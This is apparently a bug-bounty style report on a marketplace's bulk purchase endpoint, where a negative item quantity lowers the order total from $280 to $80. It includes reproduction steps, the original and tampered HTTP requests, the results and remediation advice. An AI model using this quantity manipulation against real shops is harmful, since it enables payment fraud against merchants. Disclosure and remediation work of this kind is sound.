# Negative Quantity Manipulation Allows Purchasing $280 Worth of Content for $80

## Description

**Affected URL:** https://marketplace.pwnedbox.site/  
**Affected Endpoint:** `POST /index.php?action=purchases-bulk`

The bulk purchase functionality is vulnerable to improper quantity validation. The server accepts negative quantities submitted through the purchase request and uses them when calculating the final order amount.

While reviewing the order, I intercepted the bulk purchase request and changed the quantity of one article from `1` to `-1`. The application accepted the modified quantity and deducted the negative item amount from the price of the other item.

As a result, I was able to purchase content worth **$280 for only $80**. The order was successfully processed, and the amount was deducted from my wallet.

This indicates that the application does not properly validate purchase quantities on the server side before processing payments.

## Steps to Reproduce

1. Visit https://marketplace.pwnedbox.site/
2. Select two paid articles/content items:
   - 1500 Words priced at $100.
   - 3000 Words priced at $180.
3. Add both items to the purchase selection.
4. Proceed to the order review page.
5. Intercept the bulk purchase request using Burp Suite.
6. Locate the `items` object in the JSON request body.
7. Change the quantity of `article_1500` from `1` to `-1`, while keeping the quantity of `article_3000` as `1`.
8. Forward the modified request.
9. Observe that the application accepts the negative quantity and calculates the purchase amount using the manipulated values.
10. Verify that the order is successfully processed and only **$80** is deducted from the wallet instead of the original **$280**.

## POC (Proof of Concept)

### 1. Original Request

The original request contains a quantity of `1` for both articles.

```http
POST /index.php?action=purchases-bulk HTTP/2
Host: marketplace.pwnedbox.site
Content-Type: application/json

{
  "items": {
    "article_1500": 1,
    "article_3000": 1
  }
}
```

### 2. Modified Request

I changed the quantity of `article_1500` from `1` to `-1`.

```http
POST /index.php?action=purchases-bulk HTTP/2
Host: marketplace.pwnedbox.site
Content-Type: application/json

{
  "items": {
    "article_1500": -1,
    "article_3000": 1
  }
}
```

### 3. Observed Result

The application accepted the modified request and processed the order with the following calculation:

| Content | Quantity | Unit Price | Subtotal |
|---|---:|---:|---:|
| 1500 Words | -1 | $100.00 | -$100.00 |
| 3000 Words | 1 | $180.00 | $180.00 |
| **Total Charged** | | | **$80.00** |

**Original purchase value:** $280.00  
**Manipulated purchase value:** $80.00  
**Amount bypassed:** $200.00

The order was successfully placed, and the wallet balance was updated from $300.00 to $220.00, confirming that only $80.00 was deducted.

### Screenshot Evidence

<img width="1035" height="732" alt="Screenshot 2026-12-01 144224" src="https://github.com/user-attachments/assets/6e70a3fb-52a4-471e-80db-4719dc7edd75" />
<img width="1917" height="1073" alt="Screenshot 2026-12-01 144042" src="https://github.com/user-attachments/assets/2ec079ee-fc7f-41e2-8dfc-b2b38dcee0ef" />
<img width="1917" height="1013" alt="Screenshot 2026-12-01 144032" src="https://github.com/user-attachments/assets/8fecea97-73e3-4e40-bebc-290126ce4c3d" />


### Video PoC

```
https://drive.google.com/file/d/1kG47HjCWgmwzpRbYQhO8jZMsRVcErAVn/view?usp=sharing

```

## Impact

This vulnerability allows users to manipulate purchase quantities and reduce the amount charged for bulk purchases.

Potential impacts include:

- **Financial Loss:** The platform may provide paid content while receiving less payment than its actual value.
- **Payment Manipulation:** Negative item quantities can offset the cost of other purchased items.
- **Business Logic Bypass:** The bulk purchase system can be manipulated by submitting invalid quantities.
- **Unauthorized Purchases at Reduced Prices:** Users can acquire paid content for significantly less than its intended price.
- **Repeated Exploitation:** The issue may be exploited across multiple orders to cause ongoing revenue loss.
- **Purchase Record Integrity:** Negative quantities may cause inconsistencies in purchase records, accounting, and sales reporting.

In my testing, I was able to purchase content worth **$280 for $80**, and the application successfully processed the order and deducted the manipulated amount from my wallet.

## Remediation

1. Implement strict server-side validation for all purchase quantities.
2. Reject zero or negative quantities for items being purchased.
3. Enforce reasonable maximum purchase quantities.
4. Calculate purchase totals exclusively on the server using trusted item prices and validated quantities.
5. Never allow negative item subtotals to offset the price of other items.
6. Validate the complete purchase request before deducting wallet funds or creating purchase records.
7. Ensure that the wallet deduction amount matches the server-calculated total.
8. Reject requests containing invalid quantities or inconsistent purchase calculations.

## References

- [CWE-1284 – Improper Validation of Specified Quantity in Input](https://cwe.mitre.org/data/definitions/1284.html)
- [CWE-20 – Improper Input Validation](https://cwe.mitre.org/data/definitions/20.html)
- [OWASP – Business Logic Vulnerabilities](https://owasp.org/www-community/attacks/Business_logic_vulnerability)
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
